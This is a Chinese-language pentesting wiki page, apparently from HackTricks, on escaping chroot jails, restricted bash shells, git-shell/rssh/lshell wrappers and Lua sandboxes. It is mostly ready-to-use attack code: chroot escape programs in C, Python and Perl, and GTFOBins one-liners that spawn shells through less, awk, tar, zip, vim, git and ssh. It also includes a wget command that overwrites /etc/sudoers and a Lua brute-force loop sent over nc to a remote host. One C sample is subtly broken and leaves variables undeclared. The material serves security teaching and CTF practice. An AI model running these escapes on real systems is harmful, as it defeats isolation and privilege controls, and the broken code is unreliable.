# <span class="translation-source-anchor" id="escaping-from-jails"></span>逃离 Jail

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**搜索** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **查看是否能执行任何带有“Shell”属性的二进制文件**

## <span class="translation-source-anchor" id="chroot-escapes"></span>逃离 Chroot

摘自[维基百科](https://en.wikipedia.org/wiki/Chroot#Limitations)：chroot 机制**并非用于防范** **特权**（**root**）**用户**的蓄意篡改。在大多数系统中，chroot 环境无法正确嵌套；拥有足够权限的 chroot 程序**可能会再次执行 chroot，从而逃逸**。\
通常，这意味着要逃逸，你需要在 chroot 环境中拥有 root 权限。<sup>[[4]](#references)</sup>

> [!TIP]
> **工具** [**chw00t**](https://github.com/earthquake/chw00t)旨在利用以下场景逃离 `chroot`。<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + 当前工作目录

> [!WARNING]
> 如果你在 chroot 环境中是**root**，就**可以通过创建** **另一个 chroot**来逃逸。这是因为在 Linux 中，两个 chroot 无法共存。因此，如果你创建一个文件夹，然后在该新文件夹中**创建新的 chroot**，同时**你位于其外部**，那么你就会处于**新 chroot 的外部**，因此也就回到了文件系统中。
>
> 这是因为 chroot 通常不会将你的工作目录切换到指定目录，因此你可以创建一个 chroot，却仍处于它的外部。<sup>[[4]](#references)[[5]](#references)</sup>

通常，在 chroot jail 中找不到 `chroot` 二进制文件，但你**可以编译、上传并执行**一个二进制文件：

<details>

<summary>C：break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + 已保存的文件描述符

> [!WARNING]
> 这与前一种情况类似，不过此时**攻击者会保存指向当前目录的文件描述符**，然后**在一个新文件夹中创建 chroot**。最后，由于他可以在 chroot **之外** **访问**该 **FD**，他便访问它并**逃逸**。<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C：break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS（Unix 域套接字）

> [!WARNING]
> 文件描述符可以通过 Unix 域套接字传递，因此：
>
> - 创建一个子进程（fork）
> - 创建 UDS，以便父进程和子进程进行通信
> - 在子进程中，于另一个文件夹内运行 chroot
> - 在父进程中，创建一个指向新子进程 chroot 环境之外某个目录的文件描述符
> - 通过 UDS 将该文件描述符传递给子进程
> - 子进程对该文件描述符执行 chdir；由于它指向 chroot 环境之外的位置，子进程便能逃出隔离环境。<sup>[[5]](#references)[[6]](#references)</sup>

### Root + Mount

> [!WARNING]
>
> - 将根设备（/）挂载到 chroot 内的一个目录中
> - chroot 到该目录
>
> 这在 Linux 中是可行的。<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - 将 procfs 挂载到 chroot 内的一个目录中（如果尚未挂载）
> - 查找 root/cwd 条目不同的 PID，例如：/proc/1/root
> - chroot 到该条目。<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + Fork

> [!WARNING]
>
> - 创建一个子进程，并 chroot 到文件系统中更深处的另一个目录，然后切换到该目录
> - 从父进程中，将子进程所在的目录移动到子进程 chroot 之前的一个目录中
> - 这样，子进程就会发现自己位于 chroot 环境之外。<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - 进程能否使用 `ptrace` 附加到另一个进程，取决于凭据、能力以及 Yama 等已启用的安全模块；因此，系统策略可能会限制同一用户进行调试。<sup>[[8]](#references)</sup>
> - 如果允许附加，你可以使用 ptrace 附加到某个进程，并在其中执行 shellcode（[参见此示例](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)）。<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash 隔离环境

### <span class="translation-source-anchor" id="enumeration"></span>枚举

获取隔离环境的信息：

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>修改 PATH

检查是否可以修改 PATH 环境变量。<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>使用 vim

如果 Vim 可用，请将其 `shell` 选项设置为你能够执行的 shell，然后调用 `:shell`。<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>分页器和帮助查看器

许多受限环境仍提供**分页器**或**帮助查看器**。利用它们通常比尝试重建 `PATH` 更快。

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

如果 `git` 可用，它的 `--paginate` 选项会将输出发送到 `less` 或 `$PAGER`；如果可以利用分页器逃逸，这会很有用。<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>常见的 GTFOBins 单行命令

确定哪些二进制文件可用后，先测试显而易见的 shell 启动器：

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

如果你只能向允许执行的命令**注入参数**（而不能自由运行该命令），也要查看 **GTFOArgs**。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>创建脚本

检查能否创建一个内容为 _/bin/bash_ 的可执行文件

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>通过 SSH 获取 Bash

如果你通过 SSH 访问，通常可以要求服务器执行**其他程序**，而不是受限的登录 shell。<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

如果 `ssh` 是本地少数几个获准使用的二进制文件之一，别忘了它也可以被当作 **GTFOBin** 利用；它的 `LocalCommand` 和 `ProxyCommand` 选项会执行本地配置的辅助命令。<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>声明

在 Bash 中，nameref 会将赋值重定向到另一个变量；而向 `BASH_CMDS` 添加元素，则会将该命令加入 Bash 的内部命令哈希表。<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wget 的 `-O` 选项会将下载的内容写入指定的输出文件；如果该路径可写，就可能借此覆盖诸如 `/etc/sudoers` 这样的文件。<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>受限 shell 包装器（`git-shell`、`rssh`、`lshell`）

有些环境不会让你进入普通的 `rbash`，而是进入 **包装器**，例如 `git-shell`、`rssh` 或 `lshell`：

- `git-shell` 只接受服务器端 Git 命令，以及 `~/git-shell-commands/` 中的任何内容。如果该目录存在，运行 `help` 可列出允许的自定义操作。如果你能在那里**写入**，放入该目录的任何可执行文件都可以被调用。<sup>[[3]](#references)</sup>
- `rssh` / `lshell` 通常只允许使用 `scp`、`sftp`、`rsync` 或类似 Git 的操作。在这些情况下，首先应关注**文件写入手段**：将 `authorized_keys`、shell 启动文件或辅助脚本上传到可写位置，然后通过 `ssh -t ...` 重新连接。
- 如果包装器只过滤命令行，就枚举可调用的二进制文件，然后转而使用 **GTFOBins / GTFOArgs**。

### <span class="translation-source-anchor" id="other-tricks"></span>其他技巧

还要检查：

- [**Fireshell Security - 受限 Linux Shell 转义技巧**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - 逃逸受限 Linux Shell**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**以下页面也可能很有趣：**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python 沙箱

以下页面介绍了逃逸 Python 沙箱的技巧：


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua 沙箱

在此页面中，你可以找到在 Lua 中可访问的全局函数：[https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base)。<sup>[[16]](#references)</sup>

如果标准函数 `load`、`string.char` 和 `os.execute` 可用，它们可以构建并运行此代码块。<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

也可以使用 `rawget` 获取表函数，而不是使用点号语法。<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

使用 `pairs` 枚举库表。<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

`pairs` 枚举表索引的顺序未指定，因此不要依赖某个特定函数排在首位。如果需要执行某个特定函数，可以通过加载不同的 Lua 环境并调用库中的第一个函数来进行暴力尝试。<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**获取交互式 Lua Shell**：如果你处于受限的 Lua Shell 中，可以调用 `debug.debug()` 进入交互模式，从而获得一个新的 Lua Shell（希望它不受限制）。<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Chw00t：如何逃逸各种 Chroot 方案（Bucsay Balazs，DeepSec 演讲及幻灯片）](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [GNU Bash 参考手册 – 受限 Shell](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Linux 手册页](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – chroot 逃逸工具](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Linux 手册页](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Linux 手册页](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Linux 手册页](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Vim 文档](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Bash 内置命令 – GNU Bash 参考手册](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Bash 变量 – GNU Bash 参考手册](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [GNU Wget 手册](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – OpenBSD 手册页](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – OpenBSD 手册页](https://man.openbsd.org/ssh_config)
- [16] [Lua 5.4 参考手册](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs：参数注入利用向量列表](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
